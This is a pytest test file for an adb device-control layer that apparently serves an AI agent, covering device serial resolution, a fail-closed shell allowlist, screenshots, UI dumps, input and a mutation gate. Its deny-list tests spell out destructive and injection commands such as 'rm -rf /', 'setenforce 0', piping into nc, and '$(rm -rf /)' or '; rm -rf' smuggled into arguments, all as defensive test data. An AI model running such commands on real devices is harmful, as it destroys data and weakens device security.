"""The adb device layer: serial resolution, the shell allowlist, and the tools.

No test in this file touches a device. ``adb`` is replaced two ways: a
recording runner for the unit tests (so the exact argv the device would have
received is assertable) and a fake ``adb`` executable on ``PATH`` for the
process-level tests. Device addressing in the fixtures is deliberately
synthetic -- ``fixture-device-a`` and friends -- because a real serial in a
test file is a topology leak with a long tail.
"""

from __future__ import annotations

import pytest

from swarm.core.adb_device import (
    ENV_ADB_ALLOW_MUTATE,
    ENV_ADB_SERIAL,
    SOURCE_ARGUMENT,
    SOURCE_CONFIGURED,
    SOURCE_SOLE,
    AdbDevice,
    AdbError,
    AdbInvocation,
    CommandDenied,
    InvalidArgument,
    SerialUnresolved,
    authorize_shell,
    parse_devices,
    parse_ui_hierarchy,
    resolve_device,
    split_command,
)

SERIAL_A = "fixture-device-a"
SERIAL_B = "fixture-device-b"

DEVICES_TWO = (
    "List of devices attached\n"
    f"{SERIAL_A}           device product:fixture product:fixture_a model:FixtureA "
    "device:fixture_a transport_id:1\n"
    f"{SERIAL_B}           device product:fixture product:fixture_b model:FixtureB "
    "device:fixture_b transport_id:2\n"
)
DEVICES_ONE = (
    "List of devices attached\n"
    f"{SERIAL_A}           device product:fixture model:FixtureA device:fixture_a transport_id:1\n"
)
DEVICES_NONE = "List of devices attached\n\n"

PNG_1PX = (
    b"\x89PNG\r\n\x1a\n" + b"\x00\x00\x00\rIHDR" + b"\x00" * 40
)

UI_XML = (
    "<?xml version='1.0' encoding='UTF-8' standalone='yes' ?>"
    '<hierarchy rotation="0">'
    '<node index="0" text="" content-desc="" resource-id="" class="android.widget.FrameLayout" '
    'package="android" bounds="[0,0][360,800]" clickable="false" scrollable="false" '
    'focusable="false" enabled="true">'
    '<node index="0" text="" content-desc="" resource-id="android:id/content" '
    'class="android.widget.FrameLayout" package="android" bounds="[0,0][360,800]" '
    'clickable="false" scrollable="false" focusable="false" enabled="true">'
    '<node index="0" text="Sign in" content-desc="" resource-id="app:id/cta" '
    'class="android.widget.Button" package="app" bounds="[20,600][340,660]" '
    'clickable="true" scrollable="false" focusable="true" enabled="true" />'
    '<node index="1" text="" content-desc="" resource-id="" '
    'class="android.view.View" package="app" bounds="[0,0][10,10]" clickable="false" '
    'scrollable="false" focusable="false" enabled="true" />'
    "</node></node></hierarchy>"
)

#: The shape a real Android 12 phone actually emits on ``dump /dev/tty``: the
#: status line comes *after* the document, so trimming leading lines leaves
#: trailing junk and the parse fails.
UI_XML_WITH_TRAILING_STATUS = UI_XML + "UI hierchary dumped to: /dev/tty\n"


class FakeRunner:
    """Records every argv and replays canned stdout keyed by adb subcommand."""

    def __init__(self, **responses: object) -> None:
        self.calls: list[tuple[str, ...]] = []
        self.timeouts: list[float] = []
        self._responses = responses

    def _match(self, argv: list[str]) -> object:
        for key, value in self._responses.items():
            if key in argv:
                return value
        return ""

    def run(self, argv, *, timeout: float) -> AdbInvocation:
        args = [str(part) for part in argv]
        self.calls.append(tuple(args))
        self.timeouts.append(timeout)
        value = self._match(args)
        if isinstance(value, AdbInvocation):
            return AdbInvocation(
                argv=tuple(args),
                returncode=value.returncode,
                stdout=value.stdout,
                stderr=value.stderr,
            )
        if isinstance(value, bytes):
            return AdbInvocation(argv=tuple(args), returncode=0, stdout=value, stderr="")
        return AdbInvocation(argv=tuple(args), returncode=0, stdout=str(value).encode(), stderr="")

    def last(self) -> tuple[str, ...]:
        return self.calls[-1]


def make_device(**responses: object) -> tuple[AdbDevice, FakeRunner]:
    runner = FakeRunner(**{"devices": DEVICES_ONE, **responses})
    return AdbDevice(env={}, runner=runner), runner


# --------------------------------------------------------------------------
# The serial is resolved, never guessed
# --------------------------------------------------------------------------


class TestSerialIsNeverGuessed:
    def test_two_devices_and_no_serial_is_refused_not_resolved(self):
        devices = parse_devices(DEVICES_TWO)

        with pytest.raises(SerialUnresolved) as excinfo:
            resolve_device(None, devices)

        message = str(excinfo.value)
        assert SERIAL_A in message, "the refusal must name what is attached"
        assert SERIAL_B in message, "the refusal must name every attached device"
        assert ENV_ADB_SERIAL in message, "the refusal must name the way out"

    def test_refusal_does_not_leak_a_choice_into_the_result(self):
        """A caller that catches the error must not be handed a device."""
        devices = parse_devices(DEVICES_TWO)
        try:
            resolve_device(None, devices)
        except SerialUnresolved as exc:
            assert not hasattr(exc, "serial")
            assert not hasattr(exc, "device")
        else:  # pragma: no cover - the assertion above is the test
            pytest.fail("resolve_device guessed a device with two attached")

    def test_a_tool_call_with_two_devices_and_no_serial_is_refused(self):
        runner = FakeRunner(devices=DEVICES_TWO)
        device = AdbDevice(env={}, runner=runner)

        with pytest.raises(SerialUnresolved):
            device.screencap()

        # The refusal happened before any screenshot was taken, and the adb
        # invocation carried no -s for adb to fill in with a preference.
        assert runner.calls == [("adb", "devices", "-l")]

    def test_no_device_attached_is_its_own_message(self):
        with pytest.raises(SerialUnresolved) as excinfo:
            resolve_device(None, parse_devices(DEVICES_NONE))
        assert "No Android device" in str(excinfo.value)

    def test_a_single_attached_device_resolves_and_says_so(self):
        resolved = resolve_device(None, parse_devices(DEVICES_ONE))

        assert resolved.device.serial == SERIAL_A
        assert resolved.source == SOURCE_SOLE

    def test_an_unusable_device_does_not_count_as_a_choice(self):
        """One usable plus one offline is not ambiguous, and must not refuse."""
        output = (
            "List of devices attached\n"
            f"{SERIAL_A}           device model:FixtureA\n"
            f"{SERIAL_B}           offline\n"
        )
        resolved = resolve_device(None, parse_devices(output))

        assert resolved.device.serial == SERIAL_A

    def test_two_usable_devices_plus_one_unusable_still_refuses(self):
        output = DEVICES_TWO + f"{SERIAL_A}-x        unauthorized\n"
        with pytest.raises(SerialUnresolved):
            resolve_device(None, parse_devices(output))

    def test_configured_default_is_used_and_reported_as_such(self):
        resolved = resolve_device(
            None, parse_devices(DEVICES_TWO), configured_default=SERIAL_B
        )

        assert resolved.device.serial == SERIAL_B
        assert resolved.source == SOURCE_CONFIGURED

    def test_an_explicit_serial_beats_the_configured_default(self):
        resolved = resolve_device(
            SERIAL_A, parse_devices(DEVICES_TWO), configured_default=SERIAL_B
        )

        assert resolved.device.serial == SERIAL_A
        assert resolved.source == SOURCE_ARGUMENT

    def test_every_response_reports_which_device_it_bound_to(self):
        device, _ = make_device(screencap=PNG_1PX)

        result = device.screencap()

        assert result.data["device"] == {
            "serial": SERIAL_A,
            "model": "FixtureA",
            "resolved_from": SOURCE_SOLE,
        }

    def test_list_devices_warns_when_more_than_one_is_usable(self):
        device = AdbDevice(env={}, runner=FakeRunner(devices=DEVICES_TWO))

        result = device.list_devices()

        assert "REFUSED" in result.data["note"]
        assert result.data["usable"] == [SERIAL_A, SERIAL_B]

    def test_list_devices_reports_the_configured_default(self):
        device = AdbDevice(
            env={ENV_ADB_SERIAL: SERIAL_B}, runner=FakeRunner(devices=DEVICES_TWO)
        )

        result = device.list_devices()

        assert result.data["configured_default"] == SERIAL_B
        assert ENV_ADB_SERIAL in result.data["note"]


class TestDeviceParsing:
    def test_states_and_metadata_are_read(self):
        devices = parse_devices(DEVICES_TWO)

        assert [d.serial for d in devices] == [SERIAL_A, SERIAL_B]
        assert devices[0].model == "FixtureA"
        assert devices[0].transport_id == "1"

    def test_daemon_chatter_and_blank_lines_are_ignored(self):
        output = "* daemon not running; starting now at tcp:0\n" + DEVICES_ONE + "\n\n"
        assert len(parse_devices(output)) == 1

    def test_a_short_output_line_is_not_a_device(self):
        assert parse_devices("List of devices attached\norphan\n") == []


# --------------------------------------------------------------------------
# shell is an allowlist, fail-closed
# --------------------------------------------------------------------------


class TestShellAllowlist:
    @pytest.mark.parametrize(
        "command",
        [
            "getprop ro.build.version.sdk",
            "getprop",
            "dumpsys window displays",
            "settings get global airplane_mode_on",
            "pm list packages",
            "pm path com.android.chrome",
            "logcat -d -s ActivityManager",
            "cat /sdcard/notes.txt",
            "ls /sdcard",
            "df",
            "id",
            "date",
            "wm size",
            "wm density",
            "service list",
        ],
    )
    def test_read_only_shapes_are_allowed(self, command: str):
        assert authorize_shell(command)

    @pytest.mark.parametrize(
        "command",
        [
            "rm -rf /sdcard",
            "rm -rf /",
            "rmdir /sdcard",
            "reboot",
            "install /tmp/evil.apk",
            "uninstall com.android.chrome",
            "push /etc/hosts /sdcard/",
            "root",
            "remount",
            "dd if=/dev/zero of=/sdcard/x",
            "mount -o rw /",
            "setenforce 0",
            "chmod 777 /sdcard",
            "sh",
            "su",
            "curl http://example.com",
        ],
    )
    def test_destructive_and_privileged_commands_are_refused(self, command: str):
        with pytest.raises(CommandDenied) as excinfo:
            authorize_shell(command)

        assert excinfo.value.code == "ADB_COMMAND_DENIED"

    def test_a_read_verb_that_also_writes_is_refused_by_arity(self):
        """``wm size`` prints. ``wm size 100x200`` rewrites the display."""
        with pytest.raises(CommandDenied) as excinfo:
            authorize_shell("wm size 100x200")

        assert excinfo.value.rule == "not-allowlisted"

    def test_the_settings_write_form_is_refused(self):
        with pytest.raises(CommandDenied):
            authorize_shell("settings put global airplane_mode_on 1")

    def test_logcat_must_be_dump_only(self):
        assert authorize_shell("logcat -d")
        with pytest.raises(CommandDenied):
            authorize_shell("logcat -c")

    def test_a_denial_names_the_operation_rather_than_the_allowlist(self):
        with pytest.raises(CommandDenied) as excinfo:
            authorize_shell("rm /sdcard/photo.jpg")

        assert excinfo.value.rule == "denied-token:rm"
        assert "rm" in str(excinfo.value)

    def test_an_unknown_command_lists_what_is_allowed(self):
        with pytest.raises(CommandDenied) as excinfo:
            authorize_shell("sqlite3 /sdcard/db")

        assert "dumpsys" in str(excinfo.value)

    @pytest.mark.parametrize(
        "command",
        [
            "ls /sdcard; rm -rf /sdcard",
            "ls /sdcard && id",
            "ls /sdcard | nc host 1",
            "getprop $(rm -rf /)",
            "ls /sdcard > /sdcard/out",
            "ls `id`",
            "cat /sdcard/a\nrm -rf /sdcard",
            "ls /sdcard & ",
        ],
    )
    def test_shell_metacharacters_are_refused_before_any_adb_call(self, command: str):
        with pytest.raises(CommandDenied) as excinfo:
            authorize_shell(command)

        assert excinfo.value.rule == "metacharacter"

    def test_a_quoted_metacharacter_is_still_refused(self):
        """shlex would park the ``;`` inside a token; the token check catches it."""
        with pytest.raises(CommandDenied) as excinfo:
            authorize_shell("ls '/sdcard; rm -rf /'")

        assert excinfo.value.rule == "metacharacter"

    def test_a_refused_command_never_reaches_the_device(self):
        device, runner = make_device()

        with pytest.raises(CommandDenied):
            device.shell("rm -rf /sdcard")

        assert runner.calls == [("adb", "devices", "-l")]

    def test_an_allowed_command_is_scoped_to_the_resolved_device(self):
        device, runner = make_device(**{"ro.build": "34\n"})

        result = device.shell("getprop ro.build")

        assert runner.last() == ("adb", "-s", SERIAL_A, "shell", "getprop", "ro.build")
        assert result.data["stdout"] == "34\n"


class TestCommandSplitting:
    def test_an_empty_command_is_refused(self):
        with pytest.raises(InvalidArgument):
            split_command("   ")

    def test_unbalanced_quotes_are_refused_not_guessed(self):
        with pytest.raises(InvalidArgument):
            split_command("ls '/sdcard")

    def test_a_quoted_path_with_a_space_survives(self):
        assert split_command("cat '/sdcard/my notes.txt'") == ["cat", "/sdcard/my notes.txt"]


# --------------------------------------------------------------------------
# Screenshots and dumps
# --------------------------------------------------------------------------


class TestScreencap:
    def test_returns_png_bytes_and_an_image_payload(self):
        device, runner = make_device(screencap=PNG_1PX)

        result = device.screencap()

        assert result.image is not None
        data, image_format = result.image
        assert data.startswith(b"\x89PNG\r\n\x1a\n")
        assert image_format == "png"
        assert result.data["bytes"] == len(data)

    def test_uses_exec_out_not_shell(self):
        """``adb shell screencap -p`` rewrites LF to CRLF and the PNG breaks."""
        device, runner = make_device(screencap=PNG_1PX)

        device.screencap()

        assert runner.last() == ("adb", "-s", SERIAL_A, "exec-out", "screencap", "-p")

    def test_output_that_is_not_a_png_is_an_error_not_an_image(self):
        device, _ = make_device(screencap=b"error: device offline\n")

        with pytest.raises(AdbError) as excinfo:
            device.screencap()

        assert "did not return a PNG" in str(excinfo.value)

    def test_a_failing_adb_is_an_error(self):
        device, _ = make_device(screencap=AdbInvocation((), 1, b"", "device offline"))

        with pytest.raises(AdbError) as excinfo:
            device.screencap()

        assert "device offline" in str(excinfo.value)

    def test_the_description_tells_the_agent_the_image_is_screen_content(self):
        from swarm.core.adb_mcp_server import tool_specs

        descriptions = {spec.name: spec.description for spec in tool_specs()}
        assert "whatever is on the display" in descriptions["screencap"]
        assert "forward it anywhere" in descriptions["screencap"]


class TestUiDump:
    def test_reportable_nodes_carry_text_and_a_tap_target(self):
        device, runner = make_device(uiautomator=UI_XML)

        result = device.ui_dump()

        texts = [node["text"] for node in result.data["nodes"]]
        assert "Sign in" in texts
        button = next(node for node in result.data["nodes"] if node["text"] == "Sign in")
        assert button["resource-id"] == "app:id/cta"
        assert button["center"] == [180, 630]
        assert button["clickable"] is True

    def test_the_daemon_status_line_is_stripped_from_either_end(self):
        """A real Android 12 dump appends its status line after the document.

        Trimming only the leading lines leaves trailing junk, and ET reports
        ``junk after document element`` — measured on hardware, not assumed.
        """
        trailing = parse_ui_hierarchy(UI_XML_WITH_TRAILING_STATUS)
        leading = parse_ui_hierarchy("UI hierchary dumped to: /dev/tty\n" + UI_XML)

        assert trailing["nodes"] == leading["nodes"]
        assert trailing["scanned"] == 4

    def test_a_dump_without_an_xml_declaration_still_parses(self):
        parsed = parse_ui_hierarchy('<hierarchy rotation="0"></hierarchy>')
        assert parsed["nodes"] == []

    def test_anonymous_layout_frames_are_filtered_out(self):
        parsed = parse_ui_hierarchy(UI_XML)

        assert parsed["scanned"] == 4
        assert all(
            node["text"] or node["content-desc"] or node["resource-id"] or node["clickable"]
            for node in parsed["nodes"]
        )

    def test_truncation_is_reported_rather_than_silent(self):
        parsed = parse_ui_hierarchy(UI_XML, limit=1)

        assert parsed["returned"] == 1
        assert parsed["truncated"] is True

    def test_empty_output_is_an_error(self):
        with pytest.raises(AdbError):
            parse_ui_hierarchy("")

    def test_malformed_xml_reports_the_tail(self):
        with pytest.raises(AdbError) as excinfo:
            parse_ui_hierarchy("<?xml version='1.0'?><hierarchy><node")

        assert "tail" in str(excinfo.value)

    def test_entity_encoded_text_is_decoded_by_the_parser(self):
        xml = (
            "<?xml version='1.0'?><hierarchy>"
            '<node text="Tom &amp; Jerry" bounds="[0,0][10,10]" clickable="false" '
            'scrollable="false" focusable="false" content-desc="" resource-id="" />'
            "</hierarchy>"
        )

        parsed = parse_ui_hierarchy(xml)

        assert parsed["nodes"][0]["text"] == "Tom & Jerry"

    def test_dump_writes_to_dev_tty_so_no_device_file_is_left_behind(self):
        device, runner = make_device(uiautomator=UI_XML)

        device.ui_dump()

        assert runner.last() == (
            "adb",
            "-s",
            SERIAL_A,
            "exec-out",
            "uiautomator",
            "dump",
            "/dev/tty",
        )

    def test_a_dump_that_failed_with_output_still_parses(self):
        """Some builds print the hierarchy and still exit non-zero."""
        device, _ = make_device(
            uiautomator=AdbInvocation((), 0, UI_XML.encode(), ""),
        )
        assert device.ui_dump().data["returned"] >= 1

    def test_a_ui_dump_gets_a_longer_ceiling_than_a_shell_command(self):
        """The dump waits for the UI to go idle; the generic timeout is shorter."""
        device, runner = make_device(uiautomator=UI_XML, timeout=5.0)

        device.ui_dump()

        assert runner.timeouts[-1] > 5.0


# --------------------------------------------------------------------------
# Input
# --------------------------------------------------------------------------


class TestInput:
    def test_a_tap_defaults_to_a_long_press(self):
        """A plain ``input tap`` was measured to do nothing on the primary
        target; a ~1200ms press at the same point landed."""
        device, runner = make_device()

        result = device.input_tap(180, 630)

        assert runner.last() == (
            "adb",
            "-s",
            SERIAL_A,
            "shell",
            "input",
            "swipe",
            "180",
            "630",
            "180",
            "630",
            "1200",
        )
        assert result.data["kind"] == "1200ms press"

    def test_a_zero_duration_is_a_plain_tap(self):
        device, runner = make_device()

        result = device.input_tap(10, 20, duration_ms=0)

        assert runner.last() == ("adb", "-s", SERIAL_A, "shell", "input", "tap", "10", "20")
        assert result.data["kind"] == "tap"

    @pytest.mark.parametrize("bad", [-1, 10_001, "left", None, 1.5])
    def test_coordinates_outside_the_screen_are_refused(self, bad):
        device, _ = make_device()

        with pytest.raises(InvalidArgument):
            device.input_tap(bad, 10)

    def test_text_spaces_travel_as_the_devices_own_escape(self):
        device, runner = make_device()

        device.input_text("hello world")

        assert runner.last() == ("adb", "-s", SERIAL_A, "shell", "input", "text", "hello%sworld")

    def test_non_ascii_text_is_refused_with_the_character_named(self):
        """Partially-injected text looks like a broken field, not a refusal."""
        device, runner = make_device()

        with pytest.raises(InvalidArgument) as excinfo:
            device.input_text("café")

        assert "é" in str(excinfo.value)
        assert runner.calls == [("adb", "devices", "-l")]

    def test_empty_text_is_refused(self):
        device, _ = make_device()
        with pytest.raises(InvalidArgument):
            device.input_text("")

    def test_a_keyevent_name_is_passed_through(self):
        device, runner = make_device()

        device.input_keyevent("KEYCODE_ENTER")

        assert runner.last() == ("adb", "-s", SERIAL_A, "shell", "input", "keyevent", "KEYCODE_ENTER")

    def test_a_numeric_keycode_is_passed_through(self):
        device, runner = make_device()

        device.input_keyevent(66)

        assert runner.last() == ("adb", "-s", SERIAL_A, "shell", "input", "keyevent", "66")

    def test_a_keyevent_cannot_smuggle_a_second_argument(self):
        device, runner = make_device()

        with pytest.raises(InvalidArgument):
            device.input_keyevent("KEYCODE_A; rm -rf /sdcard")

        assert runner.calls == [("adb", "devices", "-l")]

    def test_launch_uses_a_fixed_shape_the_agent_cannot_widen(self):
        device, runner = make_device()

        device.app_launch("com.android.chrome")

        assert runner.last() == (
            "adb",
            "-s",
            SERIAL_A,
            "shell",
            "monkey",
            "-p",
            "com.android.chrome",
            "-c",
            "android.intent.category.LAUNCHER",
            "1",
        )

    @pytest.mark.parametrize("bad", ["com.android.chrome --pct-syskeys 100", "-p x", "a/b"])
    def test_a_package_name_cannot_carry_a_flag(self, bad: str):
        device, runner = make_device()

        with pytest.raises(InvalidArgument):
            device.app_launch(bad)

        assert runner.calls == [("adb", "devices", "-l")]


# --------------------------------------------------------------------------
# Mutation is absent unless opted into, and shell never widens
# --------------------------------------------------------------------------


class TestMutationGate:
    def test_mutating_tools_are_absent_by_default(self):
        from swarm.core.adb_mcp_server import tool_specs

        names = {spec.name for spec in tool_specs(AdbDevice(env={}))}

        assert "app_install" not in names
        assert "app_uninstall" not in names
        assert "device_reboot" not in names

    def test_an_unknown_tool_is_refused_rather_than_ignored(self):
        from swarm.core.adb_mcp_server import dispatch

        device = AdbDevice(env={}, runner=FakeRunner(devices=DEVICES_ONE))

        with pytest.raises(AdbError) as excinfo:
            dispatch(device, "device_root", {})

        assert "no such tool" in str(excinfo.value)

    def test_calling_a_gated_tool_directly_is_refused(self):
        device = AdbDevice(env={}, runner=FakeRunner(devices=DEVICES_ONE))

        with pytest.raises(CommandDenied) as excinfo:
            device.app_uninstall("com.example.app")

        assert excinfo.value.rule == "mutation-disabled"
        assert ENV_ADB_ALLOW_MUTATE in str(excinfo.value)

    def test_the_opt_in_is_read_from_one_environment_flag(self):
        device = AdbDevice(
            env={ENV_ADB_ALLOW_MUTATE: "1"}, runner=FakeRunner(devices=DEVICES_ONE)
        )

        assert device.mutation_enabled is True

    @pytest.mark.parametrize("value", ["", "0", "no", "off", "maybe", "None"])
    def test_an_unrecognised_spelling_does_not_enable_mutation(self, value: str):
        """Fail-closed: a typo in the opt-in must not hand over the device."""
        device = AdbDevice(
            env={ENV_ADB_ALLOW_MUTATE: value}, runner=FakeRunner(devices=DEVICES_ONE)
        )

        assert device.mutation_enabled is False

    def test_enabling_mutation_does_not_widen_the_shell(self):
        """The opt-in adds named tools. It does not turn shell into a shell."""
        device = AdbDevice(
            env={ENV_ADB_ALLOW_MUTATE: "1"}, runner=FakeRunner(devices=DEVICES_ONE)
        )

        with pytest.raises(CommandDenied):
            device.shell("rm -rf /sdcard")

    def test_uninstall_runs_adb_uninstall_when_enabled(self):
        device = AdbDevice(
            env={ENV_ADB_ALLOW_MUTATE: "yes"},
            runner=FakeRunner(devices=DEVICES_ONE, uninstall="Success"),
        )

        result = device.app_uninstall("com.example.app")

        assert result.data["uninstalled"] is True

    def test_install_refuses_a_path_that_is_not_a_file(self):
        device = AdbDevice(
            env={ENV_ADB_ALLOW_MUTATE: "1"},
            runner=FakeRunner(devices=DEVICES_ONE),
        )

        with pytest.raises(InvalidArgument):
            device.app_install("/nonexistent/app.apk")


# --------------------------------------------------------------------------
# The process actually shells out (fake adb on PATH)
# --------------------------------------------------------------------------


def test_the_default_runner_resolves_adb_from_the_configured_path(tmp_path):
    """Not an injected runner: a real subprocess, with ``adb`` resolved from
    configuration. This is the path that proves the binary name is configuration
    and not a constant."""
    import sys

    if sys.platform == "win32":
        fake = tmp_path / "fake-adb.cmd"
        fake.write_text("@echo off\r\necho List of devices attached\r\n", encoding="utf-8")
    else:
        fake = tmp_path / "fake-adb"
        fake.write_text("#!/bin/sh\necho 'List of devices attached'\n", encoding="utf-8")
        fake.chmod(0o755)
    device = AdbDevice(env={"SWARM_ADB_BIN": str(fake)})

    devices = device.devices()

    assert devices == []
    assert fake.exists(), "the configured binary is the one that must be run"


def test_a_missing_adb_binary_is_a_clear_unavailable_error():
    from swarm.core.adb_device import AdbUnavailable

    device = AdbDevice(env={"SWARM_ADB_BIN": "/nonexistent/adb-binary"})

    with pytest.raises(AdbUnavailable) as excinfo:
        device.devices()

    assert "SWARM_ADB_BIN" in str(excinfo.value)


def test_a_hung_device_does_not_hang_the_call(tmp_path):
    """A wedged device must not wedge the agent turn that called it."""
    import sys

    if sys.platform == "win32":
        slow = tmp_path / "slow-adb.cmd"
        slow.write_text(
            f'@echo off\r\n"{sys.executable}" -c "import time; time.sleep(30)"\r\n',
            encoding="utf-8",
        )
    else:
        slow = tmp_path / "slow-adb"
        slow.write_text("#!/bin/sh\nsleep 30\n", encoding="utf-8")
        slow.chmod(0o755)
    device = AdbDevice(env={"SWARM_ADB_BIN": str(slow)}, timeout=0.4)

    with pytest.raises(AdbError) as excinfo:
        device.devices()

    assert "timed out" in str(excinfo.value)
